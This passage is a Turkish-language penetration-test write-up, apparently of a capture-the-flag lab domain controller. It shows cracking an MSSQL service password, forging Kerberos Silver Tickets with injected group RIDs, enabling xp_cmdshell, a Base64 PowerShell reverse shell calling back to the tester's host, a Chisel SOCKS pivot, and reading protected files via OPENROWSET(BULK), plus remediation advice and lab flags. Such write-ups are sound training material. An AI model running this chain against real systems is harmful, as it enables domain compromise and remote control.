Hash.Target......: MSSQLSVC::SIGNED:50509cb5ba65c052:943229382cbffd956...000000
Time.Started.....: Wed Dec  9 11:28:16 2026 (4 secs)
Time.Estimated...: Wed Dec  9 11:28:20 2026 (0 secs)
Kernel.Feature...: Pure Kernel (password length 0-256 bytes)
Guess.Base.......: File (/usr/share/wordlists/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#01........:  1070.2 kH/s (1.94ms) @ Accel:1024 Loops:1 Thr:1 Vec:8
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
Progress.........: 4489216/14344385 (31.30%)
Rejected.........: 0/4489216 (0.00%)
Restore.Point....: 4485120/14344385 (31.27%)
Restore.Sub.#01..: Salt:0 Amplifier:0-1 Iteration:0-1
Candidate.Engine.: Device Generator
Candidates.#01...: purdaliza -> punong
Hardware.Mon.#01.: Util: 43%

Started: Wed Dec  9 11:28:12 2026
Stopped: Wed Dec  9 11:28:22 2026
```

**Etki:** `mssqlsvc`'nin parolası **`purPLE9795!@`** olarak kırıldı.

```bash
nxc mssql 10.129.242.173 -u 'MSSQLSVC' -p 'purPLE9795!@'
```
```text
MSSQL       10.129.242.173  1433   DC01             [*] Windows 10 / Server 2019 Build 17763 (name:DC01) (domain:SIGNED.HTB) (EncryptionReq:False)
MSSQL       10.129.242.173  1433   DC01             [+] SIGNED.HTB\MSSQLSVC:purPLE9795!@
```

---

### 5.9 Bulgu #7 — SQL Auth ile Windows Auth Farkı

```bash
impacket-mssqlclient mssqlsvc:'purPLE9795!@'@DC01.signed.htb
```
```text
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Encryption required, switching to TLS
[-] ERROR(DC01): Line 1: Login failed for user 'mssqlsvc'.
```

**Neden bu hata önemli (ve nasıl düzeltildi):** `impacket-mssqlclient`, varsayılan olarak girilen kullanıcı adını bir **SQL_LOGIN** (MSSQL'e özel, AD'den bağımsız bir hesap) olarak dener. Ama `mssqlsvc`, `nxc`'nin doğruladığı gibi aslında bir **Windows/domain hesabı**; bu yüzden `-windows-auth` bayrağıyla **NTLM/Kerberos tabanlı Windows kimlik doğrulaması** zorlanmalı:

```bash
impacket-mssqlclient mssqlsvc:'purPLE9795!@'@DC01.signed.htb -windows-auth
```
```text
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Encryption required, switching to TLS
[*] ENVCHANGE(DATABASE): Old Value: master, New Value: master
[*] ENVCHANGE(LANGUAGE): Old Value: , New Value: us_english
[*] ENVCHANGE(PACKETSIZE): Old Value: 4096, New Value: 16192
[*] INFO(DC01): Line 1: Changed database context to 'master'.
[*] INFO(DC01): Line 1: Changed language setting to us_english.
[*] ACK: Result: 1 - Microsoft SQL Server 2022 RTM (16.0.1000)
[!] Press help for extra shell commands
SQL (SIGNED\mssqlsvc  guest@master)> SELECT IS_SRVROLEMEMBER('sysadmin');

-
0
```

**Gözlem:** `mssqlsvc` da doğrudan sysadmin değil — ama Windows hesabı olduğu için artık **grup üyelikleri üzerinden** bir yetki yükseltme yolu aranabilir (bkz. §5.11).

---

### 5.10 Bulgu #8 — msdb Üzerinde Impersonation İzni (Yan Bulgu)

```sql
enum_impersonate
```
```text
execute as   database   permission_name   state_desc   grantee    grantor
----------   --------   ---------------   ----------   --------   ----------------------------
b'USER'      msdb       IMPERSONATE       GRANT        dc_admin   MS_DataCollectorInternalUser
```

**Not:** Bu, SQL Server'ın yerleşik **Data Collector** (Management Data Warehouse) bileşenine ait standart bir impersonation izni; doğrudan istismar edilebilir bir yol sunmuyor, ancak eksiksiz olması için kayıt altına alındı. Asıl kritik bulgu bir sonraki adımda.

---

### 5.11 Bulgu #9 — KRİTİK: "SIGNED\IT" Windows Grubu Sysadmin

```sql
enum_logins
```
```text
name                                type_desc       is_disabled   sysadmin   securityadmin   serveradmin   setupadmin   processadmin   diskadmin   dbcreator   bulkadmin
---------------------------------   -------------   -----------   --------   -------------   -----------   ----------   ------------   ---------   ---------   ---------
sa                                  SQL_LOGIN                 0          1               0             0            0              0           0           0           0
##MS_PolicyEventProcessingLogin##   SQL_LOGIN                 1          0               0             0            0              0           0           0           0
##MS_PolicyTsqlExecutionLogin##     SQL_LOGIN                 1          0               0             0            0              0           0           0           0
SIGNED\IT                           WINDOWS_GROUP             0          1               0             0            0              0           0           0           0
NT SERVICE\SQLWriter                WINDOWS_LOGIN             0          1               0             0            0              0           0           0           0
NT SERVICE\Winmgmt                  WINDOWS_LOGIN             0          1               0             0            0              0           0           0           0
NT SERVICE\MSSQLSERVER              WINDOWS_LOGIN             0          1               0             0            0              0           0           0           0
NT AUTHORITY\SYSTEM                 WINDOWS_LOGIN             0          0               0             0            0              0           0           0           0
NT SERVICE\SQLSERVERAGENT           WINDOWS_LOGIN             0          1               0             0            0              0           0           0           0
NT SERVICE\SQLTELEMETRY             WINDOWS_LOGIN             0          0               0             0            0              0           0           0           0
scott                               SQL_LOGIN                 0          0               0             0            0              0           0           0           0
SIGNED\Domain Users                 WINDOWS_GROUP             0          0               0             0            0              0           0           0           0
```

**Neden bu zincirin can alıcı noktası:** `SIGNED\IT` — bir **Windows grubu** — doğrudan **sysadmin = 1** olarak işaretlenmiş. Bu, `SIGNED\IT` grubunun herhangi bir üyesinin (veya Kerberos bileti bu grubu PAC'inde taşıyan **herhangi bir kimliğin**) MSSQL'de otomatik olarak tam yönetici yetkisine sahip olacağı anlamına geliyor. Bizim `mssqlsvc` hesabımız bu grubun gerçek bir üyesi değil — ama bir **Silver Ticket** ile PAC'e bu grubun RID'ini **sahte olarak ekleyebiliriz**, çünkü MSSQL, kendi anahtarıyla şifrelenmiş bir Kerberos biletinin PAC içeriğini **KDC'ye danışmadan doğrudan güveniyor**.

---

### 5.12 Bulgu #10 — IT Grubunun RID'inin ve Domain SID'inin Hesaplanması

```sql
SELECT SUSER_SID('SIGNED\IT')
```
```text

-----------------------------------------------------------
b'0105000000000005150000005b7bb0f398aa2245ad4a1ca451040000'
```

```bash
python3 -c "from impacket.dcerpc.v5.dtypes import SID; print(SID(bytes.fromhex('0105000000000005150000005b7bb0f398aa2245ad4a1ca451040000')).formatCanonical())"
```
```text
S-1-5-21-4088429403-1159899800-2753317549-1105
```

**Analiz:** SID'in son 4 baytı (`51040000`, little-endian = `0x451` = **1105**) grubun RID'i; geri kalanı ise domain'in kendi kimliğini oluşturan **domain SID**: `S-1-5-21-4088429403-1159899800-2753317549`. Bu iki değer, bir sonraki adımda `impacket-ticketer`'ın `-domain-sid` ve `-groups` parametreleri için gerekiyor.

---

### 5.13 Silver Ticket Üretimi — PAC'e IT Grubunun Enjeksiyonu

**Adım 1 — Kırılan parolayı NT hash'ine çevir:**

```bash
python3 -c 'import hashlib; print(hashlib.new("md4", "purPLE9795!@".encode("utf-16le")).hexdigest())'
```
```text
ef699384c3285c54128a3ee1ddb1a0cc
```

**Adım 2 — `MSSQLSvc` SPN'i için, PAC'inde `SIGNED\IT` (RID 1105) grup üyeliği olan bir Silver Ticket üret:**

```bash
impacket-ticketer -nthash ef699384c3285c54128a3ee1ddb1a0cc \
  -domain-sid S-1-5-21-4088429403-1159899800-2753317549 \
  -domain signed.htb \
  -spn MSSQLSvc/DC01.signed.htb:1433 \
  -groups 1105 \
  Administrator
```
```text
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Creating basic skeleton ticket and PAC Infos
[*] Customizing ticket for signed.htb/Administrator
[*] 	PAC_LOGON_INFO
[*] 	PAC_CLIENT_INFO_TYPE
[*] 	EncTicketPart
[*] 	EncTGSRepPart
[*] Signing/Encrypting final ticket
[*] 	PAC_SERVER_CHECKSUM
[*] 	PAC_PRIVSVR_CHECKSUM
[*] 	EncTicketPart
[*] 	EncTGSRepPart
[*] Saving ticket in Administrator.ccache
```

**Neden `-nthash` olarak `mssqlsvc`'nin hash'i kullanılıyor, kullanıcı adı `Administrator` olsa bile:** Bir Silver Ticket, hedef **servisin** (burada MSSQL, yani `mssqlsvc` hesabının) anahtarıyla şifrelenmelidir — çünkü bileti doğrulayacak olan taraf bu servisin kendisi. Biletin içinde hangi kullanıcı adının yazılı olduğu (`Administrator`) sadece görüntü amaçlı; gerçek yetki, PAC içindeki **grup RID listesinden** geliyor.

---

### 5.14 Sahte Sysadmin Yetkisinin Doğrulanması

```bash
export KRB5CCNAME=Administrator.ccache
impacket-mssqlclient -no-pass -k DC01.signed.htb
```
```text
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Encryption required, switching to TLS
[*] ENVCHANGE(DATABASE): Old Value: master, New Value: master
[*] ENVCHANGE(LANGUAGE): Old Value: , New Value: us_english
[*] ENVCHANGE(PACKETSIZE): Old Value: 4096, New Value: 16192
[*] INFO(DC01): Line 1: Changed database context to 'master'.
[*] INFO(DC01): Line 1: Changed language setting to us_english.
[*] ACK: Result: 1 - Microsoft SQL Server 2022 RTM (16.0.1000)
[!] Press help for extra shell commands
SQL (SIGNED\Administrator  dbo@master)>
```

**Etki:** Oturum artık **`dbo@master`** — yani sunucuda tam **sysadmin** yetkisi var. PAC'e enjekte edilen `SIGNED\IT` (RID 1105) grup üyeliği, MSSQL tarafından sorgusuzca kabul edildi.

---

### 5.15 xp_cmdshell Etkinleştirme ve User Flag

```sql
enable_xp_cmdshell
```
```text
INFO(DC01): Line 196: Configuration option 'show advanced options' changed from 0 to 1. Run the RECONFIGURE statement to install.
INFO(DC01): Line 196: Configuration option 'xp_cmdshell' changed from 0 to 1. Run the RECONFIGURE statement to install.
```

```sql
xp_cmdshell whoami
```
```text
output
---------------
signed\mssqlsvc
NULL
```

**Gözlem:** İşletim sistemi komutları artık çalışıyor, ancak süreç **`signed\mssqlsvc`** (Silver Ticket'ın "sahte" Administrator kimliği değil, SQL Server'ın gerçek işletim sistemi servis hesabı) bağlamında yürütülüyor — bu farkın önemi §5.19'da netleşecek.

```sql
xp_cmdshell "dir C:\Users\mssqlsvc\Desktop"
```
```text
output
--------------------------------------------------
 Volume in drive C has no label.
 Volume Serial Number is BED4-436E
NULL
 Directory of C:\Users\mssqlsvc\Desktop
NULL
10/02/2025  08:50 AM    <DIR>          .
10/02/2025  08:50 AM    <DIR>          ..
12/09/2026  08:12 AM                34 user.txt
               1 File(s)             34 bytes
               2 Dir(s)   6,393,233,408 bytes free
NULL
```

```sql
xp_cmdshell "type C:\Users\mssqlsvc\Desktop\user.txt"
```
```text
output
--------------------------------
3fe6c0d38e41c93da6913ad0433048c6
NULL
```

---

### 5.16 Bulgu #11 — Etkileşimli Reverse Shell

`xp_cmdshell`'in her çağrıda tek komut çalıştırması, kalıcı bir oturum için yetersiz; bu yüzden Base64 kodlanmış bir PowerShell reverse shell payload'ı tetiklendi:

**Adım 1 — Kali'de dinleyiciyi başlat:**

```bash
rlwrap nc -lvnp 4444
```

**Adım 2 — xp_cmdshell üzerinden payload'ı çalıştır:**

```sql
EXEC xp_cmdshell 'powershell -nop -W hidden -nonI -ep bypass -c "[Text.Encoding]::UTF8.GetString([Convert]::FromBase64String(''JExIT1NUID0gIjEwLjEwLjE0LjI0IjsgJExQT1JUID0gNDQ0NDsgJFRDUENsaWVudCA9IE5ldy1PYmplY3QgTmV0LlNvY2tldHMuVENQQ2xpZW50KCRMSE9TVCwgJExQT1JUKTsgJE5ldHdvcmtTdHJlYW0gPSAkVENQQ2xpZW50LkdldFN0cmVhbSgpOyAkU3RyZWFtUmVhZGVyID0gTmV3LU9iamVjdCBJTy5TdHJlYW1SZWFkZXIoJE5ldHdvcmtTdHJlYW0pOyAkU3RyZWFtV3JpdGVyID0gTmV3LU9iamVjdCBJTy5TdHJlYW1Xcml0ZXIoJE5ldHdvcmtTdHJlYW0pOyAkU3RyZWFtV3JpdGVyLkF1dG9GbHVzaCA9ICR0cnVlOyAkQnVmZmVyID0gTmV3LU9iamVjdCBTeXN0ZW0uQnl0ZVtdIDEwMjQ7IHdoaWxlICgkVENQQ2xpZW50LkNvbm5lY3RlZCkgeyB3aGlsZSAoJE5ldHdvcmtTdHJlYW0uRGF0YUF2YWlsYWJsZSkgeyAkUmF3RGF0YSA9ICROZXR3b3JrU3RyZWFtLlJlYWQoJEJ1ZmZlciwgMCwgJEJ1ZmZlci5MZW5ndGgpOyAkQ29kZSA9IChbdGV4dC5lbmNvZGluZ106OlVURjgpLkdldFN0cmluZygkQnVmZmVyLCAwLCAkUmF3RGF0YSAtMSkgfTsgaWYgKCRUQ1BDbGllbnQuQ29ubmVjdGVkIC1hbmQgJENvZGUuTGVuZ3RoIC1ndCAxKSB7ICRPdXRwdXQgPSB0cnkgeyBJbnZva2UtRXhwcmVzc2lvbiAoJENvZGUpIDI+JjEgfSBjYXRjaCB7ICRfIH07ICRTdHJlYW1Xcml0ZXIuV3JpdGUoIiRPdXRwdXRgbiIpOyAkQ29kZSA9ICRudWxsIH0gfTsgJFRDUENsaWVudC5DbG9zZSgpOyAkTmV0d29ya1N0cmVhbS5DbG9zZSgpOyAkU3RyZWFtUmVhZGVyLkNsb3NlKCk7ICRTdHJlYW1Xcml0ZXIuQ2xvc2UoKQ=='')) | Invoke-Expression"'
```

```text
listening on [any] 4444 ...
connect to [10.10.14.24] from (UNKNOWN) [10.129.145.245] 50268
whoami
signed\mssqlsvc
```

---

### 5.17 Bulgu #12 — OS Seviyesinde Gerçek Yetkiler (Sahte Sysadmin'in Sınırları)

```powershell
whoami /all
```
```text
USER INFORMATION
----------------

User Name       SID
=============== ==============================================
signed\mssqlsvc S-1-5-21-4088429403-1159899800-2753317549-1103


GROUP INFORMATION
-----------------

Group Name                                 Type             SID                                                             Attributes
========================================== ================ =============================================================== ==================================================
Everyone                                   Well-known group S-1-1-0                                                         Mandatory group, Enabled by default, Enabled group
BUILTIN\Users                              Alias            S-1-5-32-545                                                    Mandatory group, Enabled by default, Enabled group
BUILTIN\Pre-Windows 2000 Compatible Access Alias            S-1-5-32-554                                                    Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\SERVICE                       Well-known group S-1-5-6                                                         Mandatory group, Enabled by default, Enabled group
CONSOLE LOGON                              Well-known group S-1-2-1                                                         Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\Authenticated Users           Well-known group S-1-5-11                                                        Mandatory group, Enabled by default, Enabled group
NT AUTHORITY\This Organization             Well-known group S-1-5-15                                                        Mandatory group, Enabled by default, Enabled group
NT SERVICE\MSSQLSERVER                     Well-known group S-1-5-80-3880718306-3832830129-1677859214-2598158968-1052248003 Enabled by default, Enabled group, Group owner
LOCAL                                      Well-known group S-1-2-0                                                         Mandatory group, Enabled by default, Enabled group
Authentication authority asserted identity Well-known group S-1-18-1                                                        Mandatory group, Enabled by default, Enabled group
Mandatory Label\High Mandatory Level       Label            S-1-16-12288


PRIVILEGES INFORMATION
----------------------

Privilege Name                Description                        State
============================= ================================== ========
SeIncreaseQuotaPrivilege      Adjust memory quotas for a process Disabled
SeChangeNotifyPrivilege       Bypass traverse checking           Enabled
SeCreateGlobalPrivilege       Create global objects              Enabled
SeIncreaseWorkingSetPrivilege Increase a process working set     Disabled


USER CLAIMS INFORMATION
-----------------------

User claims unknown.

Kerberos support for Dynamic Access Control on this device has been disabled.
```

**Neden bu kritik:** Grup listesinde **`SIGNED\IT`** veya **`Domain Admins`** hiçbir yerde yok! Bu, §5.14'teki "sysadmin" yetkisinin **yalnızca MSSQL katmanında, sahte bir Kerberos PAC'i aracılığıyla** var olduğunu, gerçek işletim sistemi/AD token'ının ise `mssqlsvc`'nin **gerçek, kısıtlı** haklarını yansıttığını kanıtlıyor:

```sql
xp_cmdshell "type C:\Users\Administrator\Desktop\root.txt"
```
```text
Access is denied.
```

**Sonuç:** `xp_cmdshell`'in başlattığı `cmd.exe` süreci, **gerçek** `mssqlsvc` OS token'ıyla çalışıyor (sahte PAC grupları bu yeni sürece taşınmıyor) ve bu token'ın `Administrator`'ın masaüstüne erişim izni yok.

---

### 5.18 Bulgu #13 — Chisel ile SOCKS Pivot (Yalnızca 1433 Açıkken İç Ağa Erişim)

Bu ortamda dışarıya yalnızca `1433` açık olduğundan (§5.1), daha ileri impacket araçlarının (ör. farklı bir SPN için bilet alma, SMB tabanlı işlemler) dahili portlara ulaşabilmesi için elde ettiğimiz OS kabuğu üzerinden bir **ters SOCKS tüneli** kuruldu.

**Adım 1 — Chisel'i hedefe indir:**

```powershell
Invoke-WebRequest -Uri http://10.10.14.24/chisel_win64.exe -OutFile C:\Windows\Temp\chisel.exe
```

```powershell
whoami
dir
```
```text
signed\mssqlsvc
```

```powershell
pwd
```
```text
Path
----
C:\Windows\Temp
```

**Adım 2 — Hedefte Chisel istemcisini, Kali'deki sunucuya ters bağlanacak ve bir SOCKS proxy açacak şekilde başlat:**

```powershell
Start-Process -FilePath C:\Windows\Temp\chisel.exe -ArgumentList "client 10.10.14.24:8080 R:socks" -NoNewWindow
```

**Adım 3 — Kali tarafında dosyayı servis et ve Chisel sunucusunu başlat:**

```bash
python3 -m http.server 80
```
```text
Serving HTTP on 0.0.0.0 port 80 (http://0.0.0.0:80/) ...
10.129.145.245 - - [09/Dec/2026 12:19:27] "GET /chisel_win64.exe HTTP/1.1" 200 -
10.129.145.245 - - [09/Dec/2026 12:21:54] "GET /chisel_win64.exe HTTP/1.1" 200 -
```

```bash
./chisel server --reverse --port 8080
```
```text
2026/12/09 12:22:38 server: Reverse tunnelling enabled
2026/12/09 12:22:38 server: Fingerprint qag4vMe0/NA3KHk01vVEIBK3shkW49kRIs2llTdD+Ao=
2026/12/09 12:22:38 server: Listening on http://0.0.0.0:8080
2026/12/09 12:22:49 server: session#1: Client version (1.12.0-rc3) differs from server version (1.12.0~rc2-0kali1)
2026/12/09 12:22:49 server: session#1: Open (user=- addr=10.129.145.245:62956 remotes=R:127.0.0.1:1080:socks)
2026/12/09 12:22:49 server: session#1: tun: proxy#R:127.0.0.1:1080=>socks: Listening
```

**Etki:** Kali'de `127.0.0.1:1080` üzerinde bir SOCKS5 proxy açıldı; bu tünel üzerinden `proxychains` ile hedefin **yalnızca içeriden erişilebilir olan** herhangi bir portuna (ve gerekirse MSSQL'in kendisine de farklı bir yoldan) ulaşmak artık mümkün.

---

### 5.19 İkinci Silver Ticket — Domain Admins + IT Gruplarının Birlikte Enjeksiyonu

`xp_cmdshell`'in OS seviyesinde yetersiz kaldığı kanıtlandığına göre (§5.17), bu sefer MSSQL oturumunun PAC'ine hem **`Domain Admins` (RID 512)** hem **`IT` (RID 1105)** birlikte enjekte edilerek daha kapsamlı bir SQL-seviyesi yetki denendi; kullanıcı adı bu noktada önemsiz çünkü yetki tamamen RID/gruplardan geliyor:

```bash
impacket-ticketer -nthash ef699384c3285c54128a3ee1ddb1a0cc \
  -domain-sid S-1-5-21-4088429403-1159899800-2753317549 \
  -domain signed.htb \
  -spn MSSQLSvc/DC01.signed.htb:1433 \
  -user-id 1103 \
  -groups '512,1105' \
  doesntmatter
```
```text
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[*] Creating basic skeleton ticket and PAC Infos
[*] Customizing ticket for signed.htb/doesntmatter
[*] 	PAC_LOGON_INFO
[*] 	PAC_CLIENT_INFO_TYPE
[*] 	EncTicketPart
[*] 	EncTGSRepPart
[*] Signing/Encrypting final ticket
[*] 	PAC_SERVER_CHECKSUM
[*] 	PAC_PRIVSVR_CHECKSUM
[*] 	EncTicketPart
[*] 	EncTGSRepPart
[*] Saving ticket in doesntmatter.ccache
```

**Neden `-user-id 1103` kullanıldı:** Bu, `mssqlsvc`'nin kendi RID'i — biletin "gerçek" sahibi olarak `mssqlsvc`'nin kimliğini taşıması, PAC doğrulamasının tutarlı görünmesini sağlıyor; `doesntmatter` ismi ise yalnızca görüntüleme amaçlı, hiçbir işlevsel etkisi yok.

```bash
export KRB5CCNAME=doesntmatter.ccache
proxychains impacket-mssqlclient -no-pass -k DC01.signed.htb
```
```text
[proxychains] config file found: /etc/proxychains4.conf
[proxychains] preloading /usr/lib/x86_64-linux-gnu/libproxychains.so.4
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] DLL init: proxychains-ng 4.17
[proxychains] DLL init: proxychains-ng 4.17
Impacket v0.14.0.dev0 - Copyright Fortra, LLC and its affiliated companies

[proxychains] Strict chain  ...  127.0.0.1:1080  ...  10.129.145.245:1433  ...  OK
[*] Encryption required, switching to TLS
[*] ENVCHANGE(DATABASE): Old Value: master, New Value: master
[*] ENVCHANGE(LANGUAGE): Old Value: , New Value: us_english
[*] ENVCHANGE(PACKETSIZE): Old Value: 4096, New Value: 16192
[*] INFO(DC01): Line 1: Changed database context to 'master'.
[*] INFO(DC01): Line 1: Changed language setting to us_english.
[*] ACK: Result: 1 - Microsoft SQL Server 2022 RTM (16.0.1000)
[!] Press help for extra shell commands
SQL (SIGNED\mssqlsvc  dbo@master)> SELECT * FROM OPENROWSET(BULK 'C:\Users\Administrator\Desktop\root.txt', SINGLE_CLOB) AS Contents;
BulkColumn
---------------------------------------
b'3486b3261b0ead2d9660ccb0c8d91b08\r\n'
```

---

### 5.20 Bulgu #14 — OPENROWSET(BULK) ile xp_cmdshell'in Erişemediği Dosyayı Okuma

**`OPENROWSET(BULK ...)`** MSSQL'in yerleşik, dosya içeriğini düz veri olarak okumak için tasarlanmış bir fonksiyonu (`BULK` → dosyayı ham oku, `SINGLE_CLOB` → tek bir metin bloğu olarak döndür). Burada bir **güvenlik zafiyeti** olarak kullanıldı: dosya, `Administrator`'ın masaüstünden **hiçbir ek işletim sistemi süreci başlatmadan**, doğrudan SQL Server motorunun kendi belleği içinden okundu.

**Neden `xp_cmdshell` başarısız olurken `OPENROWSET(BULK)` başarılı oluyor:** `xp_cmdshell`, komutu çalıştırmak için **tamamen ayrı, yeni bir `cmd.exe` süreci** başlatıyor ve bu yeni süreç, `mssqlsvc`'nin **standart, kısıtlanmış** işletim sistemi token'ını alıyor (§5.17'de kanıtlandığı gibi `Domain Admins`/`IT` grupları bu token'da yok). `OPENROWSET(BULK ...)` ise **yeni bir süreç başlatmıyor**; dosya okuma işlemini doğrudan SQL Server motor sürecinin (`sqlservr.exe`) kendi belleği içinde, bu sürecin halihazırda etkinleştirilmiş olan (genellikle `SeBackupPrivilege` gibi NTFS DACL kontrollerini atlayan) ayrıcalıklarıyla gerçekleştiriyor. Bu, iki farklı dosya erişim yolunun **aynı Windows hesabı** altında bile birbirinden tamamen farklı sonuçlar verebileceğinin klasik bir örneği.

---

### 5.21 Root Flag

```text
b'3486b3261b0ead2d9660ccb0c8d91b08\r\n'
```

**Etki:** `root.txt`'nin içeriği, hiçbir OS-seviyesi komut çalıştırmadan, tamamen SQL sorgu motoru üzerinden okundu ve Domain Controller'ın tam ele geçirildiği teyit edildi.

---

## 6. Impact (Etki Değerlendirmesi)

| # | Bulgu | Etki |
|---|---|---|
| 1 | `SUSER_SID`/`SUSER_SNAME` ve `nxc --rid-brute` ile SID çözümleme | Kimlik doğrulaması olmayan bir kanaldan tam domain kullanıcı/grup haritası |
| 2 | `xp_dirtree` ile NTLM coercion | `mssqlsvc` servis hesabının hash'inin yakalanıp kırılması |
| 3 | `SIGNED\IT` Windows grubuna tanınan MSSQL sysadmin yetkisi | PAC enjeksiyonuyla sahte sysadmin erişimi |
| 4 | Kerberos PAC doğrulamasının MSSQL tarafından sorgulanmaması (Silver Ticket) | Krbtgt hash'ine hiç ihtiyaç duymadan tam SQL yönetici erişimi |
| 5 | `xp_cmdshell` ile OS erişimi | User Flag ve kısıtlı bir reverse shell |
| 6 | Yalnızca 1433 açıkken Chisel pivotu | Dahili erişimin genişletilmesi |
| 7 | `OPENROWSET(BULK)` ile dosya okuma | `xp_cmdshell`'in erişemediği dosyaların (Root Flag) okunması |

**Genel Sonuç:** Düşük yetkili, tek bir MSSQL kimlik bilgisiyle başlayan bu test, SQL Server'ın AD entegrasyonundaki (SID çözümleme, Kerberos PAC güveni, dosya erişim yolları arasındaki tutarsızlık) birkaç tasarım özelliğinin zincirlenmesiyle **tam Domain Compromise**'a kadar ilerledi.

---

## 7. Remediation / Mitigation Önerileri

1. **Windows Gruplarına MSSQL Sysadmin Atanmaması:** `SIGNED\IT` gibi geniş, departman bazlı bir Windows grubunun doğrudan `sysadmin` server rolüne sahip olması kaldırılmalı; MSSQL yönetici erişimi yalnızca adlandırılmış, denetlenen bireysel hesaplara veya özel amaçlı, dar kapsamlı bir gruba verilmeli.
2. **SID Çözümleme Fonksiyonlarının Kısıtlanması:** `SUSER_SNAME`/`SUSER_SID` gibi fonksiyonlar `guest` bağlamındaki hesaplar için teorik olarak kapatılamasa da, bu tür bir RID-brute-force etkinliğini tespit etmek için MSSQL audit/extended events ile olağan dışı sayıda ardışık `SUSER_SNAME` çağrısı izlenmeli.
3. **NTLM Coercion'a Karşı Önlem:** SQL Server servis hesabının giden SMB (445) trafiği ağ segmentasyonuyla kısıtlanmalı; mümkünse NTLM tamamen devre dışı bırakılıp yalnızca Kerberos kullanılmalı.
4. **Servis Hesabı Parola Gücü:** `mssqlsvc` gibi hesaplar için uzun, rastgele parolalar veya **gMSA** kullanılmalı; bu, hem Kerberoasting hem de yakalanan NetNTLMv2 hash'lerinin kırılmasını pratik olarak imkânsız hale getirir.
5. **Kerberos PAC Doğrulamasının Zorunlu Kılınması:** Mümkün olduğunda, servis hesapları için PAC doğrulamasını DC'ye danışarak yapan (`Validate PAC` destekli) yapılandırmalar tercih edilmeli; bu, Silver Ticket saldırılarının en azından tespit edilebilirliğini artırır.
6. **xp_cmdshell / OPENROWSET Kısıtlaması:** `xp_cmdshell` üretim ortamlarında kapalı tutulmalı; `OPENROWSET(BULK ...)` gibi dosya sistemi erişimi sağlayan özellikler, SQL Server servis hesabının NTFS izinleri en aza indirilerek (özellikle `SeBackupPrivilege` gibi DACL atlayan ayrıcalıklar kaldırılarak) sınırlandırılmalı.
7. **Harici Saldırı Yüzeyinin Daraltılması:** MSSQL gibi bir veritabanı servisinin doğrudan internete/harici ağa açık olması, mümkünse bir VPN veya jump-host arkasına alınarak önlenmeli.

---

## 8. Appendix

### A. Kullanılan Araçlar
`nmap`, `impacket-mssqlclient`, `nxc (NetExec)`, `responder`, `hashcat`, `python3` (MD4/SID hesaplama), `impacket-ticketer`, `rlwrap`/`nc`, Chisel, `proxychains`

### B. Flags

**User Flag:** `3fe6c0d38e41c93da6913ad0433048c6`
**Root Flag:** `3486b3261b0ead2d9660ccb0c8d91b08`
